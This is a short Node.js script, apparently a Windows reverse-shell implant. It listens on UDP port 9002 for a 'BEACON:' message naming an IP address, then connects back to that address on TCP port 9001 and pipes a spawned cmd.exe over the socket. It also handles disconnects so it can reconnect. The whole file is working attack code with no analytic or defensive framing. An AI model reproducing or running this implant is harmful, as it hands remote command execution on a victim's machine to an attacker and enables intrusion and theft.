const dgram = require('dgram');
const net = require('net');
const cp = require('child_process');
const client = dgram.createSocket('udp4');

client.on('message', (msg) => {
    const str = msg.toString();
    if (str.startsWith('BEACON:')) {
        const serverIP = str.split(':')[1];
        const shell = new net.Socket();

        shell.connect(9001, serverIP, () => {
            const sh = cp.spawn("cmd.exe", []);
            shell.pipe(sh.stdin);
            sh.stdout.pipe(shell);
            sh.stderr.pipe(shell);
        });

        // Cleanup on disconnect so it can reconnect later
        shell.on('error', () => { shell.destroy(); });
        shell.on('close', () => { shell.destroy(); });
    }
});

client.bind(9002);